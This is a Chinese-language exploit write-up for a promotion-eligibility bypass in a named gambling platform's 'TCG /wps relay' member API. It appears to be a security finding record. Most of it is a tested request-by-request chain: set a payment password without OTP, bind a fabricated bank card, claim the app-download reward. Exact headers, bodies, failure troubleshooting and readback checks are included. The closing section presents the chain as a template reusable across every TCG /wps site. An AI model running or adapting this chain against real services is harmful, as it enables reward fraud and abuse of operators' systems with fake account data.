# TCG /wps relay — MCSFE_claimAppDownloadPromotion 派奖前置闸零验证自助解除 + 活动资格绕过

## 一句话结论
活动领取接口的安全前置闸 `#629 required.withdrawal_account`（须「已设资金密码 + 已绑可提现卡」）不是由风控/KYC/人工授予，而是会员自己两次自助写操作就能满足——随后明文 JSON 带一个 uuid 即领到奖励，服务端真实落 claimed、活动一次性资格 count 1→0。**影响上限是奖励资格绕过，不是现金入账。**

## 适用面与前置条件
- 目标：TCG /wps relay 网关族（`/wps/relay/MCSFE_*` 会员活动/资金模块；Merchant 头做租户路由；`X-Gateway-Version: 1`；`ModuleId` 头选模块）
- 需要：一个**自建普通会员账号**（开放注册即得）+ 登录后拿到的**裸 Authorization token**（不加 `Bearer`）
- 账号状态：从未领取过该活动、从未绑卡、从未设资金密码（首次设置分支是零验证的关键）
- 固定头：`Merchant: <租户码>`（本目标 `88tvbhkdf1`）/ `Device: web` / `Language: CN`
- 信道：HTTPS 直连 `curl -4 -sk --noproxy '*'`，串行、间隔 ≥1.5s（活动/资金写面有风控，并发易被拦）

## 复现链（共 9 步，全部实测通过）

### 0) 基线：证明前置条件确实不存在
```
GET /wps/member/hasWithdrawalPassword
Authorization: <裸token>
Merchant: <租户码>
→ 200/17B {"success":false}                 # 无资金密码
```
配套：
```
GET /wps/v2/member/securityConfig          (X-Gateway-Version: 1)
→ bankCards.isComplete=false, paymentPassword.isComplete=false, completeProgress=12.5

GET /wps/v2/member/bankCards/bindConfig
→ {"validate":{"paymentPassword":true,"validatePaymentPassword":true,
               "authCode":false,"mobileNum":false,"email":false}}   # ★绑卡不发短信/邮箱
```

### 1) 闸 1 自助解除：首设资金密码（无 OTP / 无短信 / 无旧密码）
```
PUT /wps/member/paymentPassword
Headers: Authorization: <裸token> / Merchant: <租户码> / Device: web / Language: CN
         ModuleId: PAYMENTPASS3 / X-Gateway-Version: 1 / Content-Type: application/json
Body: {"paymentPassword":"<REDACTED_PAYMENT_PW>",
       "confirmPaymentPassword":"<REDACTED_PAYMENT_PW>",
       "checkCompleteCustomerInfo":0,
       "otpType":"sms"}
→ 200/16B {"success":true}
```
注意 `otpType:"sms"` 但实际**没有任何短信/OTP 校验**——首次设置走的是无验证分支。

### 2) 闸 2 自助解除：绑任意自造卡
```
PUT /wps/v2/member/bankCards
Headers: ModuleId: BINDCARD3 / X-Gateway-Version: 1 / Content-Type: application/json (+ 固定头)
Body: {"cardType":"B",
       "cardNumber":"4000000000000003",        # 自造/测试号段，无需真实卡
       "bankCode":"<bankCode>",
       "bankName":"<bankName>",
       "payeeName":"TESTUSER",
       "paymentPassword":"<REDACTED_PAYMENT_PW>"}
→ 200/16B {"success":true}
```
绑卡只校验资金密码；四要素/姓名/卡归属/短信全部不校验。

### 3) 读回：确认闸在服务端视角已满足（关键判据，别只看 200）
```
GET /wps/relay/MCSFE_getBankCards        (ModuleId: BINDCARD3)
→ 200/871B {"success":true,"value":[{"bankCardId":169712319,
   "cardNumber":"**********000003","withdrawAllow":"Y","transferAllow":"Y","type":"BC"}]}
```
`withdrawAllow=Y` 即 #629 前置在服务端成立。另读 securityConfig 可见
`bankCards.isComplete/paymentPassword.isComplete` 由 false→true，`completeProgress` 12.5→50。

### 4) 领取前资格基线
```
GET /wps/relay/MCSFE_getAvailablePromotions
→ APP_DOWNLOAD {"count":1,"enabled":true}，footer.count=1（响应 md5 记下当基线）
```

### 5) 决定性一发：领取
```
POST /wps/relay/MCSFE_claimAppDownloadPromotion
Headers: Authorization: <裸token> / Merchant: <租户码> / Device: web / Language: CN
         X-Gateway-Version: 1 / Content-Type: application/json
Body: {"uuid":"<promotion-uuid>"}
→ 200/307B
{"success":true,"value":[
  {"rewardType":"TICKET","value":null,"ticketType":null,
   "ticketName":"【限時福利】下載88TVB APP即送60HK$ 下載就送，搶完即止"},
  {"rewardType":"BONUS","value":0,"ticketType":null,"ticketName":null},
  {"rewardType":"POINT","value":0,"ticketType":null,"ticketName":null}]}
```
越过 #252/#629 进入奖励派发分支，返回活动奖励清单。

### 6) 反证「响应桩」：服务端确实落库
```
POST /wps/relay/MCSFE_claimAppDownloadPromotion/     # 尾斜杠复投，同 body
→ 400/93B {"success":false,"errorCode":"prom.claim.processed","message":"活动已领取"}

GET /wps/relay/MCSFE_getAvailablePromotions
→ APP_DOWNLOAD {"count":0,"enabled":false}，footer.count 0
  响应 md5 由 d9ae5ee6fd522885 → 31f4cb50e85bfa28
```
**count 1→0 是「服务端状态真实变更」的硬证据**，一次领取权被消耗。
尾斜杠复投只是反证手段，**不要误读成绕过**。

### 7) 资金 delta（如实记录，别把资格绕过当现金入账）
```
GET /wps/v2/wallets/balance?typeId=0
GET /wps/v2/wallets/balance?typeId=2
→ 均 200/332B，md5 6efa01f0106c125b（发前发后逐字节同构）
   SAFE_BOX accountId=<自有> balance=0
```
BONUS/POINT 结算值确为 0；60HK$ 是 TICKET 形态，票券面额/可用性未读回。

## 判据（成立 / 不成立）
| 现象 | 结论 |
|---|---|
| claim 返回 200 `{"success":true,"value":[...]}` 且随后 count 1→0 / enabled→false | 成立（资格被消耗，服务端真落库） |
| 只有 200 但 count 不变 | 可疑，可能是响应桩/活动未绑定，需尾斜杠复投 + 读回双证 |
| `400 #252 app_download_bonus_uuid_missing` | **不是「缺 uuid 闸」**，见下 |
| `400 prom.claim.processed` | 已领过，说明手法本身成立，只是该账号/活动已被消耗 |
| `#629 required.withdrawal_account` 仍出现 | 前置闸未真正满足，回第 3 步用 getBankCards 核实 withdrawAllow |

## 失败原因（假阴性排查，最容易踩的三个）
1. **用加密信封发 claim 会恒失败**：body 写成 `{"value":"<DES密文>"}` 时恒回 `400 #252 app_download_bonus_uuid_missing`。服务端**只从顶层明文 body 取 `uuid`**。历史上把 #252 当「缺 uuid 闸」是错的；把信封形态当「字段未被消费」更是误判闸位。
2. **缺 `Merchant` 头**：租户路由失败，所有 MEMBER/MCSFE 面直接报错或串到别租户配置。
3. **跳过第 1 步直接绑卡**：`paymentPassword` 校验失败（bindConfig 里 `validatePaymentPassword:true`），绑卡不成 → #629 永远不满足。
4. **移植到别的租户前先读 bindConfig**：若 `authCode / mobileNum / email` 任一为 `true`，说明该租户配了二次验证，本条零验证链不成立，需要真实收码。

## 影响上限与未闭环项（如实声明）
- 已确证：奖励请求被业务受理并置 claimed、活动一次性资格被消耗，而该资格的全部安全前置均由用户自助零验证满足 → **业务逻辑/资格绕过 (medium)**。
- 未确证：BONUS/POINT=0，未形成现金入账；60HK$ 为 TICKET 形态，`ticketDetails`/免费投注面未读数，票券是否真实可用未确认。
- 旁路读数失败记录（别再重复踩）：`/lgw/accounts` 带 Merchant 头仍 401 `CUSTOMER_NOT_LOGIN`（未换发 LGW 会话）；`/wps/relay/MCSFE_getPendingTransactionCount` 真实时间窗回 `400 #766 request_param_err`。

## 通用化价值
同一套「自助解除资金前置闸 → 领取派奖」模板可迁移到所有 TCG /wps 系站群的 MCSFE 活动接口：
先打 `hasWithdrawalPassword` + `bindConfig` 两发判定零验证可行性，再走 `paymentPassword` → `bankCards` → `getBankCards(withdrawAllow)` → `claim*` 四段，
最后用「尾斜杠复投 + 活动计数读回」双证排除响应桩。